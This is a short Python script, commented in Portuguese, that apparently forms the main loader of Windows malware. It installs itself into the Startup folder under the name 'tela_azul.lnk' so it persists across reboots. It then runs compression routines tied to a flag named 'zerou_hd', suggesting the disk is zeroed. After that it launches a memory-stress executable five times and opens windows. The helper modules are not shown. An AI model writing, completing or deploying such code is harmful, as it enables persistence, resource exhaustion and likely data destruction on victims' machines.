import subprocess
import compress_decompress
import tab_open
import sys
import os
import threading
from win32com.client import Dispatch

def iniciar_com_windows():
    caminho_programa = (
        sys.executable if getattr(sys, "frozen", False)
        else os.path.abspath(__file__)
    )

    shell = Dispatch("WScript.Shell")
    pasta_inicializar = shell.SpecialFolders("Startup")
    atalho = os.path.join(pasta_inicializar, "tela_azul.lnk")
    
    shortcut = shell.CreateShortCut(atalho)

    shortcut.Targetpath = caminho_programa
    shortcut.WorkingDirectory = os.path.dirname(caminho_programa)
    shortcut.save()

pasta = getattr(sys, "_MEIPASS", os.path.dirname(os.path.abspath(__file__)))

ram_stress = os.path.join(pasta, "ram_stress.exe")

# 1. Configurar inicialização do Windows
try:
    iniciar_com_windows()
except Exception as erro:
    print(f"Erro ao configurar inicialização: {erro}")

# 2. Compactar primeiro
dados = compress_decompress.compactar()

# 3. Monitorar zerou_hd
def monitorar():
    while not compress_decompress.zerou_hd:
        threading.Event().wait(0.1)

    # 5. Abrir os executáveis C
    for i in range(5):
        subprocess.Popen([ram_stress])
        
    tab_open.abrir_janelas()


threading.Thread(target=monitorar, daemon=True).start()

# 4. Descompactar
compress_decompress.descompactar(dados)